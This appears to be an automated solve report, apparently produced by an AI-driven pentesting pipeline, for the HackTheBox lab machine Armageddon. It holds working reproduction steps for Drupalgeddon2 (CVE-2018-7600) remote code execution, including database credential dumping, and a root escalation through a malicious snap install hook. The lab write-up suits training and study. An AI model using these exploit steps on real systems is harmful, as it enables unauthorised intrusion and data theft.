# Armageddon (HTB machine 323)

- **Difficulty** 39 (Easy), Linux
- **Started** 2026-11-27T01:10:21Z, IP `10.129.48.89`
- **ArTeX task** 84
- **User flag** `c89c74619eece226bae72724aa7a2f47` — accepted
- **Root flag** `2145053d6a597dbdbf859f9ef5a3e4de` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 140 blobs referencing `10.129.48.89`.
- ArTeX task `84`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Drupalgeddon2 (CVE-2018-7600) unauthenticated remote code execution (finding #164, `rce`)
  - **high** — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook (finding #165, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.48.89 port 80/tcp (22/tcp SSH is a separate service used later in the chain). (finding #164)
- Software: Drupal 7 core 7.56 (CHANGELOG.txt: Drupal 7.56, 2017-06-21; X-Generator: Drupal 7), served by Apache/2.4.6 (CentOS) PHP/5.4.16. (finding #164)
- Endpoints/parameters: POST /?q=user/password with name[#post_render][], name[#type], name[#markup] (form poisoning) followed by POST /?q=file/ajax/name/%23value/<form_build_id> (trigger). (finding #164)
- Preconditions: none — unauthenticated. Clean URLs are disabled, so all routes must use the ?q= form. (finding #164)
- Asset: 10.129.48.89 / armageddon.htb (Linux armageddon.htb 3.10.0-1160.6.1.el7.x86_64) (finding #165)
- Interface: SSH (tcp/22), interactive shell as brucetherealadmin (finding #165)
- Misconfigured rule: (root) NOPASSWD: <redacted> install * in sudoers (finding #165)
- Software: snap 2.47.1-1.el7, snapd 2.47.1-1.el7, series 16, centos 7 (finding #165)
- Prerequisite: Password for brucetherealadmin (recovered from the Drupal 7.56 sites/default/settings.php via the CVE-2018-7600 RCE, finding #164) (finding #165)
- Attacker requirement: Write access to a home directory (/home/brucetherealadmin) plus /usr/sbin/mksquashfs (mode 0755 root:root) on the target (finding #165)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #164 (critical, `rce`) — Drupalgeddon2 (CVE-2018-7600) unauthenticated remote code execution**
- **Attack path:** The Drupal 7.56 site at http://10.129.48.89/ (HackTheBox "Armageddon") is unpatched against Drupalgeddon2 (CVE-2018-7600): an unauthenticated attacker can inject #post_render / #type / #markup properties into the cached user/password form and have PHP's passthru() run arbitrary OS commands as the web server user apache (uid=48).
- **Reproduction / commands:** (1) Confirm the version and stack: curl -s --noproxy '*' http://10.129.48.89/CHANGELOG.txt | head -3 curl -si --noproxy '*' http://10.129.48.89/ | head -12 → Server: Apache/2.4.6 (CentOS) PHP/5.4.16, X-Generator: Drupal 7. (2) Stage 1 — poison the user/password form so its name element is a markup element rendered by passthru: curl -si --noproxy '*' -X POST \ … (3) Stage 2 — trigger rendering of the poisoned cached form (form-XXXX from step 2): curl -s --noproxy '*' -X POST \ 'http://10.129.48.89/?q=file/ajax/name/%23value/form-XXXX' \ The command's stdout is prepended to the JSON body. (4) Repeat with any command (e.g. cat sites/default/settings.php, mysql -u drupal -pdrupaluser drupal -e "select uid,name,pass from users") to read files and the database.

**Finding #165 (high, `privilege_escalation`) — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook**
- **Attack path:** The low-privilege account brucetherealadmin on Armageddon (10.129.48.89, armageddon.htb) is granted a passwordless sudo rule for /usr/bin/snap install *. Because snap install is run as root and executes a snap's meta/hooks/install hook with root privileges, an attacker controlling a local snap file can execute arbitrary code as root — full local privilege escalation from uid 1000 to uid 0, demonstrated by reading /root/root.txt.
- **Reproduction / commands:** (1) Obtain a shell as brucetherealadmin (in this engagement: SSH with password <password omitted>, read from Drupal's settings.php through the Drupalgeddon2 RCE). (2) Confirm the sudo grant: sudo -n -l → User brucetherealadmin may run the following commands on armageddon: (root) NOPASSWD: <redacted> install * (3) Build a minimal snap tree locally containing a root hook: #!/bin/sh id > /var/snap/hacky/current/hookid 2>&1 cp /root/root.txt /var/snap/hacky/current/rootflag 2>&1 chmod -R 755 /var/snap/hacky 2>&1 (4) Upload meta/ to /home/brucetherealadmin/sb/ (SFTP), preserving mode 0755 on the hook.

### Privilege escalation

- **Finding #165 (high) — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook:** The low-privilege account brucetherealadmin on Armageddon (10.129.48.89, armageddon.htb) is granted a passwordless sudo rule for /usr/bin/snap install *. Because snap install is run as root and executes a snap's meta/hooks/install hook with root privileges, an attacker controlling a local snap file can execute arbitrary code as root — full local privilege escalation from uid 1000 to uid 0, demonstrated by reading /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 323).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=84` has status `done`, completed `2026-11-27T01:18:14.924848+00:00`.
- Findings recorded for this task: 2 (finding IDs #164, #165).
- Measured impact recorded in finding reports: #164: All of the following was executed live against 10.129.48.89: Command execution confirmed: id; hostname; uname -a returned uid=48(apache) gid=48(apache) groups=48(apache), armageddon.htb, and the kernel string Linux armageddon.htb 3.10.0-1160.6.1.el7.x86_64 ... (step 39041). File … | #165: Hook execution as root: 1 of 3 packaged snap builds produced directly observable root output; of the 3 installs, 2 completed installs successfully ("snap changed" state Done, snap listed by snap list) but their hook side-effects landed in namespaces the unprivileged user could …

### Source references

- Queue entry: `notes/queue.json` (id 323, slug `armageddon-323`, state `solved`, retired `true`).
- Task record: `data/tasks/84/` (39 files; task name `HTB Armageddon (10.129.48.89)`).
- Local ARTEX task DB findings: #164, #165.
- Captured transcripts: `data/transcripts/conv-165.jsonl`, `data/transcripts/conv-166.jsonl`, `data/transcripts/exp84-planner.jsonl`, `data/transcripts/exp84-worker-i1093.jsonl`, `data/transcripts/exp84-worker-i1102.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 140 blobs referencing `10.129.48.89`.
- Historical ARTEX run log: `.work/logs/box-323.log` (main checkout).
